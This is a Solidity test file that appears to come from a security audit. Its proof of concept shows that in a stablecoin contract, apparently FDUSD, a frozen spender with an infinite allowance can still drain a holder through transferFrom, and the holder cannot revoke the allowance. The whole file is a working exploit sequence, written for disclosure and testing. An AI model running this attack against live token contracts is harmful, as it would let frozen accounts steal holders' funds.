// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Stablecoin} from "../src/Stablecoin.sol";

interface Vm {
    function prank(address) external;
    function expectRevert() external;
}

// RwasKILL blacklist/compliance node — PoC against the REAL FDUSD source.
// Convention: test passes only if the vulnerability reproduces.
//
// Hypothesis (SK-01 / BL-01+BL-02, ERC20 freeze variant):
//   _approve is gated notFrozen(spender); _transfer checks only from/to, not the
//   caller. So (1) a holder cannot revoke an allowance to a frozen spender, and
//   (2) a frozen spender holding an infinite allowance can still drain the holder.
contract RwasKILL_FreezeBypass {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    Stablecoin token;
    address admin = address(this); // deployer == owner
    address victim = address(0xBEEF);
    address spender = address(0x5);
    address dest = address(0xDE57);

    function setUp() public {
        token = new Stablecoin();
        token.initialize("First Digital USD", "FDUSD");
        token.mint(1_000e18);                 // owner mints to itself
        token.transfer(victim, 1_000e18);     // fund the victim
    }

    function test_FrozenSpenderCanStillDrain_AndVictimCannotRevoke() public {
        // Victim grants an infinite allowance (the common pattern).
        vm.prank(victim);
        token.approve(spender, type(uint256).max);

        // Compliance action: admin freezes the spender.
        token.freeze(spender);

        // (1) Revoke trap: the victim cannot reduce/revoke the allowance,
        //     because _approve reverts on notFrozen(spender).
        vm.prank(victim);
        vm.expectRevert();
        token.approve(spender, 0);

        // (2) Freeze bypass: the frozen spender still pulls the victim's funds,
        //     because _transfer never checks msg.sender's frozen status and the
        //     max allowance skips the _approve (allowance-decrement) path.
        vm.prank(spender);
        token.transferFrom(victim, dest, 1_000e18);

        assert(token.balanceOf(dest) == 1_000e18); // funds moved despite freeze
        assert(token.balanceOf(victim) == 0);
        assert(token.allowance(victim, spender) == type(uint256).max); // still standing
    }
}
